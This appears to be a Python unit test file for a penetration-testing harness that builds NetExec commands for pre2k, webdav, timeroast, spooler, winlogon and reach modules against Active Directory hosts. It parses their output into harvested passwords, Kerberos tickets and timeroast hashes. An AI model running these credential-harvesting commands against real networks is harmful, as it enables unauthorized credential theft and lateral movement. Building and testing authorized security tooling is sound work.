"""Unit tests for tools/nxc_reads.py (pre2k, webdav, timeroast): argv builders, masking, validation,
parsers matched against verified NetExec 1.5.1 module sources, and pre2k ccache collection."""

from __future__ import annotations

import base64

import pytest

from turboharness.policy.scope import ActionClass
from turboharness.tools import nxc_reads as nr

# a credential cache as the engine reveals one: its first bytes are 05 04
CCACHE = __import__("base64").b64encode(b"\x05\x04not-a-real-cache").decode("ascii")


def _req(module="pre2k", **kw):
    base = dict(host="10.213.77.10", module=module, domain="corp.example", username="jdoe", password="P@ss!")
    base.update(kw)
    return nr.NxcReadRequest(**base)


# -- argv builders & protocols -------------------------------------------------------------------

def test_pre2k_argv_default_and_all_computers():
    argv = nr.build_argv(_req("pre2k"))
    assert argv == [
        "nxc", "ldap", "10.213.77.10", "-u", "jdoe", "-p", "P@ss!", "-d", "corp.example", "-M", "pre2k",
    ]
    argv_all = nr.build_argv(_req("pre2k", all_computers=True))
    assert argv_all[-3:] == ["-M", "pre2k", "-o", "ALL=True"][-3:]
    assert argv_all[-4:] == ["-M", "pre2k", "-o", "ALL=True"]


def test_webdav_argv_smb_domain_and_local_auth():
    argv = nr.build_argv(_req("webdav"))
    assert argv == [
        "nxc", "smb", "10.213.77.10", "-u", "jdoe", "-p", "P@ss!", "-d", "corp.example", "-M", "webdav",
    ]
    local = nr.build_argv(_req("webdav", domain=None, local_auth=True))
    assert local == [
        "nxc", "smb", "10.213.77.10", "-u", "jdoe", "-p", "P@ss!", "--local-auth", "-M", "webdav",
    ]


def test_timeroast_argv_null_session_and_authenticated():
    null_req = nr.NxcReadRequest(host="10.213.77.10", module="timeroast")
    assert nr.build_argv(null_req) == [
        "nxc", "smb", "10.213.77.10", "-u", "", "-p", "", "-M", "timeroast",
    ]
    authed = nr.build_argv(_req("timeroast", password=None, nt_hash="a" * 32))
    assert authed == [
        "nxc", "smb", "10.213.77.10", "-u", "jdoe", "-H", f"{nr._BLANK_LM}:{'a' * 32}",
        "-d", "corp.example", "-M", "timeroast",
    ]


def test_kerberos_aes_and_ccache_flags():
    aes = nr.build_argv(_req("pre2k", password=None, aes_key="b" * 64, kdc_host="dc01.corp.example"))
    assert "--aesKey" in aes and "b" * 64 in aes and "--kdcHost" in aes and "dc01.corp.example" in aes
    cc = nr.build_argv(_req("webdav", password=None, use_ccache=True, ccache_b64=CCACHE))
    assert "-k" in cc and "--use-kcache" in cc


def test_masking_hides_every_secret_form():
    pw = _req("pre2k", password="SuperSecret1!")
    assert "SuperSecret1!" not in " ".join(nr.build_argv(pw, mask=True))
    assert "SuperSecret1!" not in nr.render_command(pw)
    assert "********" in nr.render_command(pw)

    nt = _req("webdav", password=None, nt_hash="c" * 32)
    assert "c" * 32 not in nr.render_command(nt)

    aes = _req("timeroast", password=None, aes_key="d" * 64)
    assert "d" * 64 not in nr.render_command(aes)


def test_upn_username_stripped_to_sam():
    argv = nr.build_argv(_req("pre2k", username="jdoe@corp.example"))
    assert argv[argv.index("-u") + 1] == "jdoe"


# -- validation & spec round-trip ----------------------------------------------------------------

def test_validation_rejects_bad_combinations():
    with pytest.raises(ValueError):
        nr.NxcReadRequest(host="dc01.corp.example", module="pre2k")  # hostname rejected; IP required
    with pytest.raises(ValueError):
        _req("pre2k", local_auth=True, domain=None)  # local_auth is SMB only
    with pytest.raises(ValueError):
        _req("webdav", all_computers=True)  # all_computers is pre2k only
    with pytest.raises(ValueError):
        _req("timeroast", all_computers=True)
    with pytest.raises(ValueError):
        _req("webdav", nt_hash="a" * 32)  # two secrets (password + nt_hash)
    with pytest.raises(ValueError):
        nr.NxcReadRequest(host="10.0.0.1", module="pre2k", username="jdoe", domain="corp.example")  # user without secret
    with pytest.raises(ValueError):
        nr.NxcReadRequest(host="10.0.0.1", module="webdav", domain="corp.example", password="x")  # secret without user
    with pytest.raises(ValueError):
        _req("webdav", domain="corp.example", local_auth=True)  # both domain and local_auth


def test_spec_roundtrip_authenticated_and_null_session():
    spec = nr.NxcReadSpec(
        host="10.213.77.10", module="pre2k", domain="corp.example", username="jdoe",
        credential_id="loot-1", all_computers=True,
    )
    assert spec.action_class() is ActionClass.auth_traverse
    req = spec.to_request(password="secret1")
    assert req.all_computers is True and req.password == "secret1"

    null_spec = nr.NxcReadSpec(host="10.213.77.10", module="timeroast")
    null_req = null_spec.to_request()
    assert null_req.username == "" and null_req.password is None

    with pytest.raises(ValueError):
        nr.NxcReadSpec(host="10.213.77.10", module="pre2k", username="jdoe")  # missing credential_id


# -- parsers (verified against nxc 1.5.1 module sources) -----------------------------------------

def test_parse_pre2k_accounts_tgts_and_secret_separation():
    stdout = "\n".join([
        "LDAP        10.213.77.10    389    DC01             [*] Using search filter: (&(objectClass=computer)(userAccountControl=4128))",
        "PRE2K       10.213.77.10    389    DC01             Pre-created computer account: OLDWS01$",
        "PRE2K       10.213.77.10    389    DC01             Pre-created computer account: LONGCOMPUTERNAME99$",
        "PRE2K       10.213.77.10    389    DC01             [+] Found 2 pre-created computer accounts. Saved to /tmp/pre.txt",
        "PRE2K       10.213.77.10    389    DC01             [+] Successfully obtained TGT for oldws01@corp.example",
        "PRE2K       10.213.77.10    389    DC01             [-] Failed to get TGT for longcomputername99@corp.example: KDC_ERR_PREAUTH_FAILED",
        "PRE2K       10.213.77.10    389    DC01             [+] Successfully obtained TGT for 1 (pre-created) computer accounts. Saved to /tmp/ccache",
    ])
    parsed = nr.parse_nxc_read(nr.ReadModule.pre2k, stdout)
    assert parsed["module"] == "pre2k"
    assert parsed["metadata"]["precreated"] == ["OLDWS01$", "LONGCOMPUTERNAME99$"]
    assert parsed["metadata"]["tgt_accounts"] == ["oldws01$"]
    assert parsed["metadata"]["count"] == 2
    assert parsed["metadata"]["tgt_count"] == 1
    assert parsed["metadata"]["error"] is None
    assert parsed["secrets"] == [{
        "kind": "pre2k_password", "account": "oldws01$", "realm": "corp.example", "password": "oldws01",
    }]
    # Password must NOT appear in metadata
    assert "password" not in str(parsed["metadata"]).lower()


def test_parse_pre2k_truncates_password_at_14_chars():
    stdout = "PRE2K 10.213.77.10 389 DC01 [+] Successfully obtained TGT for abcdefghijklmnopqr@corp.example\n"
    parsed = nr.parse_pre2k(stdout)
    assert parsed["secrets"][0]["password"] == "abcdefghijklmn"
    assert len(parsed["secrets"][0]["password"]) == 14


def test_collect_pre2k_tickets_reads_ccache_from_workspace(tmp_path):
    from test_lsass import REAL_TICKETER_CCACHE_HEAD

    cc_dir = tmp_path / "nxc" / "modules" / "pre2k" / "ccache"
    cc_dir.mkdir(parents=True)
    (cc_dir / "oldws01.ccache").write_bytes(REAL_TICKETER_CCACHE_HEAD)
    tickets = nr.collect_pre2k_tickets(tmp_path)
    assert len(tickets) == 1
    assert tickets[0]["kind"] == "ticket"
    assert tickets[0]["account"] == "administrator"
    assert tickets[0]["realm"] == "CORP.EXAMPLE"
    assert tickets[0]["ticket_name"] == "oldws01.ccache"
    assert base64.b64decode(tickets[0]["ticket_b64"]) == REAL_TICKETER_CCACHE_HEAD


def test_parse_webdav_enabled_disabled_and_error():
    enabled_out = "WEBDAV      10.213.77.20    445    WS01             WebClient Service enabled on: 10.213.77.20\n"
    parsed = nr.parse_nxc_read(nr.ReadModule.webdav, enabled_out)
    assert parsed == {
        "module": "webdav",
        "metadata": {"enabled": True, "hosts": ["10.213.77.20"], "count": 1, "error": None},
        "secrets": [],
    }

    disabled_out = "SMB         10.213.77.20    445    WS01             [+] corp.example\\jdoe:P@ss!\n"
    parsed_off = nr.parse_webdav(disabled_out)
    assert parsed_off["metadata"] == {"enabled": False, "hosts": [], "count": 0, "error": None}

    err_out = "WEBDAV      10.213.77.20    445    WS01             [-] Error enumerating WebDAV: STATUS_ACCESS_DENIED\n"
    parsed_err = nr.parse_webdav(err_out)
    assert parsed_err["metadata"]["enabled"] is False
    assert parsed_err["metadata"]["error"] == "STATUS_ACCESS_DENIED"


def test_parse_timeroast_separates_hashes_into_secrets():
    h1 = "1001:$sntp-ms$" + "a1" * 16 + "$" + "b2" * 48
    h2 = "1105:$sntp-ms$" + "c3" * 16 + "$" + "d4" * 48
    stdout = "\n".join([
        "TIMEROAST   10.213.77.10    445    DC01             [*] Starting Timeroasting...",
        f"TIMEROAST   10.213.77.10    445    DC01             {h1}",
        f"TIMEROAST   10.213.77.10    445    DC01             {h2}",
        f"TIMEROAST   10.213.77.10    445    DC01             {h1}",  # duplicate RID ignored
    ])
    parsed = nr.parse_nxc_read(nr.ReadModule.timeroast, stdout)
    assert parsed["module"] == "timeroast"
    assert parsed["metadata"] == {"started": True, "rids": [1001, 1105], "count": 2, "error": None}
    assert parsed["secrets"] == [
        {"kind": "timeroast", "rid": 1001, "account": "RID-1001", "hash": h1},
        {"kind": "timeroast", "rid": 1105, "account": "RID-1105", "hash": h2},
    ]
    assert "$sntp-ms$" not in str(parsed["metadata"])


def test_the_spooler_winlogon_and_reach_vectors_are_netexec_s():
    r = nr.NxcReadRequest(host="10.0.0.5", module=nr.ReadModule.reach, domain="corp.example",
                                 username="admin", password="P@ss", reach_host="10.0.0.99")
    assert nr.render_command(r) == ("nxc smb 10.0.0.5 -u admin -p ******** -d corp.example "
                                           "-M test_connection -o HOST=10.0.0.99")
    local = r.model_copy(update={"module": nr.ReadModule.winlogon, "domain": None, "local_auth": True,
                                 "reach_host": None})
    assert nr.render_command(local).endswith("--local-auth -M reg-winlogon")
    assert nr.render_command(local.model_copy(update={"module": nr.ReadModule.spooler})).endswith(
        "-M spooler")
    for module in (nr.ReadModule.spooler, nr.ReadModule.winlogon, nr.ReadModule.reach):
        assert nr.PROTOCOL[module] == "smb"


def test_the_spooler_winlogon_and_reach_parsers_read_the_modules_own_lines():
    on = "SMB  10.0.0.5  445  W10  Spooler service enabled\n"
    assert nr.parse_spooler(on) == {"module": "spooler", "metadata": {"enabled": True, "error": None}, "secrets": []}
    # the module prints nothing at all when the service is not running
    assert nr.parse_spooler("SMB  10.0.0.5  445  W10  [*] Windows 10 Build 19041\n")["metadata"] == {
        "enabled": False, "error": None}
    refused = nr.parse_spooler("SMB  10.0.0.5  445  W10  [-] Protocol failed: [Errno 5] access denied\n")
    assert refused["metadata"] == {"enabled": False, "error": "Protocol failed: [Errno 5] access denied"}
    got = nr.parse_winlogon(
        "SMB  10.0.0.5  445  W10  AutoAdminLogon: 1\nSMB  10.0.0.5  445  W10  DefaultDomainName: CORP\n"
        "SMB  10.0.0.5  445  W10  DefaultUserName: svc\nSMB  10.0.0.5  445  W10  DefaultPassword: Autologon Pw\n")
    assert got == {"module": "winlogon",
                   "metadata": {"auto_logon": "1", "user": "svc", "domain": "CORP", "password_set": True, "error": None},
                   "secrets": [{"kind": "winlogon_password", "account": "svc", "realm": "CORP",
                                "password": "Autologon Pw"}]}
    assert "Autologon Pw" not in str(got["metadata"])
    bare = nr.parse_winlogon("SMB  10.0.0.5  445  W10  AutoAdminLogon:\nSMB  10.0.0.5  445  W10  DefaultPassword:\n")
    assert bare["secrets"] == [] and bare["metadata"]["password_set"] is False
    assert nr.parse_reach("SMB  10.0.0.5  445  W10  Pinged successfully\n")["metadata"] == {
        "reachable": True, "error": None}
    assert nr.parse_reach("SMB  10.0.0.5  445  W10  [-] Host unreachable\n")["metadata"] == {
        "reachable": False, "error": None}
    assert nr.parse_reach("nothing\n")["metadata"] == {"reachable": None, "error": None}


def test_reach_needs_an_address_to_reach_and_a_login():
    import pytest
    with pytest.raises(ValueError, match="reach_host"):
        nr.NxcReadRequest(host="10.0.0.5", module=nr.ReadModule.reach, domain="corp.example",
                                 username="admin", password="P@ss")
    with pytest.raises(ValueError, match="administrator"):
        nr.NxcReadRequest(host="10.0.0.5", module=nr.ReadModule.reach, reach_host="10.0.0.99")
    with pytest.raises(ValueError):
        nr.NxcReadRequest(host="10.0.0.5", module=nr.ReadModule.reach, domain="c.local",
                                 username="a", password="P@ss", reach_host="ws01")
    with pytest.raises(ValueError, match="only applies to reach"):
        nr.NxcReadRequest(host="10.0.0.5", module=nr.ReadModule.webdav, reach_host="10.0.0.99")
